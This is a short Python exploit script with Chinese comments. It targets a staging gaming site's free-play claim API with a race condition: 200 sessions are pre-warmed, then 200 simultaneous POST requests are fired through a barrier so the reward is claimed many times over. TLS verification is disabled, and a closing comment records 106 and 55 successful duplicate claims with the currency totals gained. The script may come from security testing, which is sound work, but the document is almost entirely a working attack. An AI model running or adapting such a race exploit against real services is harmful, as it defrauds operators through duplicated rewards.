# 核心竞态片段（完整脚本见 data/sessions/conv-2267/race_warm.py）
import requests, threading, time
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
API="https://api.staging.rubyscion.tech"; SD="player-portal.staging.rubyscion.tech"
H={"User-Agent":UA,"Site-Domain":SD,"Authorization":"Bearer <sessionToken>","Content-Type":"application/json"}
N=200
sessions=[requests.Session() for _ in range(N)]
for s in sessions: s.trust_env=False
# 1) 预热 TLS/keep-alive
def warm(i):
    try: sessions[i].get(API+"/player/account",headers=H,timeout=25,verify=False)
    except Exception: pass
ts=[threading.Thread(target=warm,args=(i,)) for i in range(N)]
[t.start() for t in ts]; [t.join() for t in ts]
time.sleep(1.0)
# 2) Barrier 同发
barrier=threading.Barrier(N); res=[]; lock=threading.Lock()
def fire(i):
    try:
        barrier.wait(timeout=90)
        r=sessions[i].post(API+"/player/free-play/claim",json={},headers=H,timeout=90,verify=False)
        with lock: res.append((r.status_code,r.text[:200]))
    except Exception as e:
        with lock: res.append(("ERR",str(e)[:120]))
ts=[threading.Thread(target=fire,args=(i,)) for i in range(N)]
[t.start() for t in ts]; [t.join() for t in ts]
ok=[x for x in res if x[0]==200]
print("success",len(ok),"awards",[__import__('json').loads(x[1]).get('amountAwarded') for x in ok])
# 实测 200 并发：106 次成功 152000 GC；复现 55 次 83500 GC
